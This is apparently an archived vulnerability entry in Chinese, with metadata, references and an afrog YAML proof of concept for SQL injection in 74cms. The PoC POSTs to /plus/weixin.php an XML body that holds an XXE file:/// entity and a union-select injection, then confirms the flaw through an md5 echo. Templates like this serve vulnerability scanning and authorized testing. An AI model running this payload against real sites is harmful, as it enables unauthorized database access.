---
title: '74cms-sqli-1: 74 CMS SQL 注入漏洞'
cve: ''
severity: 高危
type: ''
vendor: 74cms
product: 74cms
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/zan8in/afrog/blob/main/pocs/afrog-pocs/vulnerability/74cms-sqli-1.yaml
biupoc_url: https://poc.biu.life/ti/mW_TbVW_wxqkmAedw0iZbyVKe8Y8WHDdBBB0cIvrzXPLPVJGjJk4Aeh2SyXUq1cW4KhJvbFux5I0sj663Lo
references:
- https://github.com/chaitin/xray/blob/master/pocs/74cms-sqli-1.yml
- https://wiki.96.mk/Web%E5%AE%89%E5%85%A8/74cms/74cms%20v5.0.1%E5%89%8D%E5%8F%B0sql%E6%B3%A8%E5%85%A5/
- https://cloud.tencent.com/developer/article/1076404
- https://avd.aliyun.com/detail?id=AVD-2022-29721
- https://qkl.seebug.org/vuldb/ssvid-94145
- https://stack.chaitin.com/vuldb/detail/d4f37f6a-7622-4f74-be5f-4456a0e75f09
- https://wiki.96.mk/Web%E5%AE%89%E5%85%A8/74cms/74cms%20v4.2.126-%E5%89%8D%E5%8F%B0%E5%9B%9B%E5%A4%84sql%E6%B3%A8%E5%85%A5/
- https://mochazz.github.io/2019/12/30/74cms5.0.1%E5%89%8D%E5%8F%B0SQL%E6%B3%A8%E5%85%A5%E6%BC%8F%E6%B4%9E/
- https://qkl.seebug.org/vuldb/ssvid-94115
- https://avd.aliyun.com/product?prod=74cms
- https://www.cnvd.org.cn/flaw/show/CNVD-2020-01852
- https://github.com/Arvinthksrct/alltemplate/blob/main/74cms-sqli.yaml
- https://pentest-tools.com/vulnerabilities-exploits/74cms-ajax-commonphp-sql-injection_2582
- https://beaglesecurity.com/blog/vulnerability/74cms-sql-injection.html
- https://stack.chaitin.com/poc/detail/4751
---

# 74cms-sqli-1: 74 CMS SQL 注入漏洞

> 数据来源：[BiuPoC](https://poc.biu.life/ti/mW_TbVW_wxqkmAedw0iZbyVKe8Y8WHDdBBB0cIvrzXPLPVJGjJk4Aeh2SyXUq1cW4KhJvbFux5I0sj663Lo) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **影响产品**：74cms
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

74cms-sqli-1 app="骑士-74CMS"

## PoC

```yaml
id: 74cms-sqli-1

info:
  name: 74 CMS SQL 注入漏洞
  author: betta
  severity: high
  verified: true
  description: |-
    74cms-sqli-1 app="骑士-74CMS"
  reference:
    - https://www.uedbox.com/post/29340
  tags: 74cms,sqli
  created: 2025/03/21

set:
  rand: randomInt(200000000, 210000000)
rules:
  r0:
    request:
      method: POST
      path: /plus/weixin.php?signature=da39a3ee5e6b4b0d3255bfef95601890afd80709\xc3\x97tamp=&nonce=
      headers:
        Content-Type: text/xml
      body: <?xml version="1.0" encoding="utf-8"?><!DOCTYPE copyright [<!ENTITY test SYSTEM "file:///">]><xml><ToUserName>&test;</ToUserName><FromUserName>1111</FromUserName><MsgType>123</MsgType><FuncFlag>3</FuncFlag><Content>1%' union select md5({{rand}})#</Content></xml>
      follow_redirects: false
    expression: response.body.bcontains(bytes(md5(string(rand))))
expression: r0()
```

独立文件：[`pocs/2025/2025_74cms-sqli-1-74-cms-sql-注入漏洞.yaml`](../../pocs/2025/2025_74cms-sqli-1-74-cms-sql-注入漏洞.yaml)


## 参考链接

- 来源：https://github.com/zan8in/afrog/blob/main/pocs/afrog-pocs/vulnerability/74cms-sqli-1.yaml
- https://github.com/chaitin/xray/blob/master/pocs/74cms-sqli-1.yml
- https://wiki.96.mk/Web%E5%AE%89%E5%85%A8/74cms/74cms%20v5.0.1%E5%89%8D%E5%8F%B0sql%E6%B3%A8%E5%85%A5/
- https://cloud.tencent.com/developer/article/1076404
- https://avd.aliyun.com/detail?id=AVD-2022-29721
- https://qkl.seebug.org/vuldb/ssvid-94145
- https://stack.chaitin.com/vuldb/detail/d4f37f6a-7622-4f74-be5f-4456a0e75f09
- https://wiki.96.mk/Web%E5%AE%89%E5%85%A8/74cms/74cms%20v4.2.126-%E5%89%8D%E5%8F%B0%E5%9B%9B%E5%A4%84sql%E6%B3%A8%E5%85%A5/
- https://mochazz.github.io/2019/12/30/74cms5.0.1%E5%89%8D%E5%8F%B0SQL%E6%B3%A8%E5%85%A5%E6%BC%8F%E6%B4%9E/
- https://qkl.seebug.org/vuldb/ssvid-94115
- https://avd.aliyun.com/product?prod=74cms
- https://www.cnvd.org.cn/flaw/show/CNVD-2020-01852
- https://github.com/Arvinthksrct/alltemplate/blob/main/74cms-sqli.yaml
- https://pentest-tools.com/vulnerabilities-exploits/74cms-ajax-commonphp-sql-injection_2582
- https://beaglesecurity.com/blog/vulnerability/74cms-sql-injection.html
- https://stack.chaitin.com/poc/detail/4751
